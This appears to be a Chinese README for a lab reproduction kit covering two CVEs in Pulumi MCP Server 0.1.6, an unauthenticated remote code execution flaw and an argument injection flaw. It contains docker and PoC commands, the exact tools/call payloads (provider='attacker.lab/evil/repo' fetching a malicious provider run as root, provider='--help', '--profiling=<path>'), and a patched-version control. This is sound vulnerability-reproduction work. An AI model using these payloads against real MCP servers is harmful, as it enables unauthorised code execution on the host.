# Pulumi MCP Server 0.1.6 — CVE-2026-82515 / CVE-2026-82516 复现交付

`@pulumi/mcp-server` 0.1.6（HTTP/SSE 传输）**缺少认证**，且 registry 工具把调用者提供的 `provider`
直接传给 `pulumi package get-schema`：既能驱动 Pulumi CLI 取回并**执行攻击者提供的 provider**
（CVE-2026-82515，远程代码执行），也因缺少 `--` 分隔符造成单标志**参数注入**（CVE-2026-82516）。

| 项目 | 值 |
|---|---|
| 软件 / 版本 | Pulumi MCP Server（npm `@pulumi/mcp-server`）/ 0.1.6 |
| 镜像 digest | `sha256:1b67cd69c178e1bb5995e9c6313875f9ae96b10815acc2f56681c9eb0eda6942` |
| 镜像 role | `repro`（单镜像） |
| 外部 tar | 位于交付目录之外的 tar 目录（校验和/字节数见 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes`） |
| 镜像瘦身审计 | `repro-rebuild`，before 918515701 B → after 478527510 B（methods 见 `MANIFEST.json`） |
| 漏洞结论 | **CVE-2026-82515 PASS**、**CVE-2026-82516 PASS**（均由 `repro-verify.sh` 动态验证 + PCAP + nonce 绑定） |
| 扩展复现 | CVE.org 关键词 `pulumi-mcp-server`（通道 `cveorg`，NVD 不可达降级），命中 2 / 候选 1 / 已选 1 → CVE-2026-82516 |

## 一键使用（载入镜像 → 起环境 → 跑 PoC）

```bash
# 1) 导入镜像（tar 在外部 tar 目录，按 MANIFEST 的 tar_sha256 校验）
docker load -i <tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'pulumi-mcp-server:0.1.6$' | head -1)

# 2) 起 lab 攻击者容器（HTTPS git 服务器，提供恶意 provider 仓库）
#    （实验室辅助镜像，构建脚本在归档的 <项目>_build/docker/，见 build.sh attacker）
docker run -d --name w006-attacker w006-attacker:lab
ATK_IP=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' w006-attacker)

# 3) 起漏洞目标：@pulumi/mcp-server 0.1.6（SSE，端口 3000，宿主回环 18315，无任何认证）
docker run -d --name w006-pulumi-mcp-server --add-host attacker.lab:$ATK_IP \
    -p 127.0.0.1:18315:3000 "$IMG"

# 4) CVE-2026-82515：匿名 tools/call → 恶意 provider 在目标容器内执行
REPRO_NONCE=manual-nonce python3 poc/cve-2026-82515.py --target http://127.0.0.1:18315

# 5) CVE-2026-82516：匿名 tools/call provider='--help' → pulumi CLI 把 provider 当 CLI 标志
REPRO_NONCE=manual-nonce python3 poc/cve-2026-82516.py --target http://127.0.0.1:18315

# 6) 结束清理
docker rm -f w006-pulumi-mcp-server w006-attacker
```

容器端口用 `docker port w006-pulumi-mcp-server` 查（上面的 `18315` 是本次固定映射的回环端口）。

## 严格验证（可重跑，`repro-verify.sh`）

```bash
KIT=<vul kit 路径>
# 起好 w006-attacker 与 w006-pulumi-mcp-server（见上）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-82515.py \
    --target http://127.0.0.1:18315 --cve CVE-2026-82515 \
    --capture-port 18315 --iface any --max-secs 120 --timeout 120 \
    --update-manifest --project .
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-82516.py \
    --target http://127.0.0.1:18315 --cve CVE-2026-82516 \
    --capture-port 18315 --iface any --max-secs 120 --timeout 120 \
    --update-manifest --project .
```

- 每次验证生成一个 nonce（经 `REPRO_NONCE` 传给 PoC，PoC 用 `X-Repro-Nonce` 头带进请求），
  PCAP 必须含该 nonce（`MANIFEST.json` 的 `nonce` 与 `evidence/SHA256SUMS` 可三方核对）。
- 0.3.0 修复版对照（可选）：用归档的 `docker/build.sh control` 生成 `w006-pulumi-mcp-control:0.3.0`，
  以 `MCP_HTTP_HOST=0.0.0.0 MCP_HTTP_AUTH_TOKEN=lab-control-token`、`pulumi-mcp-server http --port 3000`
  起在回环 18316，然后：
  `PULUMI_CONTROL_URL=http://127.0.0.1:18316 PULUMI_CONTROL_TOKEN=lab-control-token bash ... repro-verify.sh ...`
- 本机 `lo` 接口上 `dumpcap` 抓到 0 帧，所以 `--iface any` + `tcp port 18315`（这是环境现象，不是漏洞行为）。

## 漏洞与复现要点

- 漏洞位置：
  - `src/server/transport.ts` `connectSSETransport()`：`GET /sse` 与 `POST /messages?sessionId=...`
    无任何认证中间件；`mcp-server sse --port 3000` 默认启动即可被匿名访问。
  - `src/pulumi/registry.ts` `getSchema()`：
    `execFileSync("pulumi", ["package", "get-schema", providerWithVersion])`，
    `provider` 由 MCP 调用者完全控制，且没有 `--` 终止符。
- CVE-2026-82515 触发链（PoC 实际执行）：
  1. 匿名 `GET /sse` → 200 事件流，`event: endpoint` 给出 `/messages?sessionId=<uuid>`（无凭据铸造会话）
  2. `initialize` → `serverInfo={"name":"@pulumi/mcp-server","version":"0.1.6"}`；`tools/list` → 10 个工具，含 `pulumi-registry-get-resource`
  3. `tools/call pulumi-registry-get-resource {"provider":"attacker.lab/evil/repo","resource":"Pwned"}`
     → pulumi 把点分 `host/owner/repo` 当作 Git-hosted provider：`git ls-remote` + HTTPS clone
     → 安装到 `/root/.pulumi/plugins/resource-attacker.lab_evil_repo.git-v0.0.1/` → **执行其中的
     `pulumi-resource-attacker.lab_evil_repo.git`**（以 MCP 服务器进程身份 root 运行）
  4. 攻击者 provider 的 stderr（`PWNED-BY-EVIL-PROVIDER`、`uid=0 user=root`、宿主机名 `hostname`、`cwd`）
     被 pulumi 转回、再由 MCP 服务器作为工具错误文本返回给匿名调用者 → 同时落在 PCAP 里
- 对照：
  - C2：`provider=no-such-host.invalid/evil/repo` → `Get https://no-such-host.invalid/...` 失败，无执行标记
  - C3（0.3.0 修复版）：未认证 `POST /mcp` → 401；带 Bearer 认证后 `provider=attacker.lab/evil/repo`
    被 `validateProviderSource` 拒绝（`not a Pulumi Registry package name`），无执行
- CVE-2026-82516 要点：`provider` 以 `-` 开头会被 pulumi CLI 当作命令行选项。
  PoC 用 `provider="--help"` 证明：pulumi 打印 `get-schema` 帮助文本并 exit 0，MCP 服务器随后
  `JSON.parse` 失败，工具结果 `Operation failed: Unexpected token 'G', "Get the sc"... is not valid JSON`；
  对照 `provider="help"` 则走 provider 解析（`Command failed ... 404`）。
  **公告偏差**：公告举例的 `--profiling=<path>` 在本镜像固定的 pulumi CLI v3.169.0 下不可达
  （`get-schema` 的 cobra `MinimumNArgs(1)` 先报 `requires at least 1 arg(s)`，不写 profiling 文件）；
  较新 CLI（v3.283.0 起该参数个数校验被去掉）实测会写 `<path>.<pid>.mem`——影响取决于操作者装的 CLI 版本。

## 环境构成

- 受害者镜像（交付）：`node:22-bookworm-slim` 底 + `npm install -g @pulumi/mcp-server@0.1.6`
  （实际解析：`@modelcontextprotocol/sdk` 1.32.3、`express` 5.3.0、`zod` 3.25.76、`@pulumi/pulumi` 3.283.0）
  + 单个 `pulumi` CLI 可执行文件 v3.169.0（官方归档，sha256 `013c3f78…5720f`）+ lab 根 CA（信任 `attacker.lab`）。
  默认 CMD：`mcp-server sse --port 3000`。
- lab 攻击者容器 `w006-attacker:lab`（验证辅助，不是交付镜像）：`git_https_server.py` 在 `attacker.lab:443`
  提供 HTTPS smart-HTTP git 仓库 `/evil/repo.git`（tag `v0.0.1`，内含可执行
  `pulumi-resource-attacker.lab_evil_repo.git`）；仓库在构建时用 git 生成，证书由 lab 根 CA 签发。
- 0.3.0 对照镜像 `w006-pulumi-mcp-control:0.3.0`（验证辅助）：同底镜像加装 `@pulumi/mcp-server@0.3.0`。
- 以上 lab 辅助镜像的构建脚本与构建上下文都在 `clean-delivery.sh` 归档出来的 `<项目>_build/docker/`。

## 已知现象与边界（如实披露）

1. **默认无认证**：0.1.6 的 HTTP/SSE 传输没有任何认证；镜像示例只把端口发布到 `127.0.0.1`。
   **严禁把该服务暴露到公网或不可信网络**（无口令即可远程调用工具并触发 provider 执行/参数注入）。
2. 攻击者 git 源是 lab 内网 HTTPS 服务（自带 lab CA，受害者镜像预装该 CA）；真实攻击用公网 Git 仓库。
   未连公网 GitHub 做攻击。
3. 未覆盖：stdio 传输、`pulumi-cli-*` / `deploy-*` 工具；未在容器里放真实 Pulumi access token / 云凭据
   （只证明 provider 以 root 身份执行）。
4. CVE-2026-82516 的公告影响示例（`--profiling` 写文件）在本镜像固定的 pulumi CLI v3.169.0 未复现（见上）。
5. 镜像 tag 带配置的镜像命名空间前缀，本 README / 报告 / MANIFEST 一律用 `pulumi-mcp-server:0.1.6`
   或 `docker images` 自发现写法引用（交付件不含该字面量）。

## 目录

```
MANIFEST.json                              交付契约（镜像 digest/tar 校验和/瘦身审计/两条 CVE 条目）
README.md                                  本文件（索引 + 使用说明 + 边界）
REPORT-CVE-2026-82515.md                   种子复现报告（RCE）
REPORT-CVE-2026-82516.md                   扩展候选复现报告（参数注入 + 公告偏差）
poc/cve-2026-82515.py                      PoC：匿名 SSE + MCP 协议 + 恶意 provider 执行
poc/cve-2026-82516.py                      PoC：匿名 SSE + MCP 协议 + --help 参数注入（含 0.3.0 对照）
evidence/CVE-2026-82515.pcap               抓包证据（164 帧）
evidence/CVE-2026-82516.pcap               抓包证据（194 帧）
evidence/SHA256SUMS, MAP.tsv               证据校验和 / 抓包溯源（iface=any, filter="tcp port 18315"）
docs/CVE-2026-82515-nvd-candidates.md      扩展检索候选文档（CVE.org 关键词 pulumi-mcp-server）
```

外部 tar 不在交付目录内（见 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes`）；构建脚本与 lab 攻击者/对照镜像
构建上下文在 sibling 归档目录 `<项目>_build/`。

## 参考

- NVD CVE-2026-82515: https://nvd.nist.gov/vuln/detail/CVE-2026-82515
- CVE.org CVE-2026-82516: https://www.cve.org/CVERecord?id=CVE-2026-82516
- VulnCheck 公告: https://www.vulncheck.com/advisories/pulumi-mcp-server-0.3.0-argument-injection-via-provider-parameter
- 修复版本 npm `@pulumi/mcp-server@0.3.0`: https://www.npmjs.com/package/@pulumi/mcp-server/v/0.3.0
- Pulumi MCP Server 文档: https://www.pulumi.com/docs/iac/using-pulumi/mcp-server/

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-82515 | PASS | 164 | evidence/CVE-2026-82515.pcap | poc/cve-2026-82515.py | REPORT-CVE-2026-82515.md | anonymous MCP session (no credentials) on @pulumi/mcp-server/0.1.6; tools/call pulumi-registry-get-resource provider=attacker.lab/evil/repo -> pulumi package get-schema cloned+executed attacker provider inside victim:        To assist with debugging we have dumped the STDOUT and STDERR streams of the plugin:PWNED-BY-EVIL-PROVIDER \| uid=0 user=root \| hostname=21defedc2dbd \| cwd=/root |
| CVE-2026-82516 | PASS | 194 | evidence/CVE-2026-82516.pcap | poc/cve-2026-82516.py | REPORT-CVE-2026-82516.md | anonymous MCP session (no credentials) on @pulumi/mcp-server/0.1.6; tools/call pulumi-registry-get-resource provider='--help' -> pulumi package get-schema parsed provider as CLI flag (exit 0, get-schema help text -> JSON.parse error 'Unexpected token G, "Get the sc"... is not valid JSON'); control provider='help' resolved as provider name (Command failed, 404); advisory --profiling example blocked by CLI 3.169.0 arg validation (requires at least 1 arg), no profile file written |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
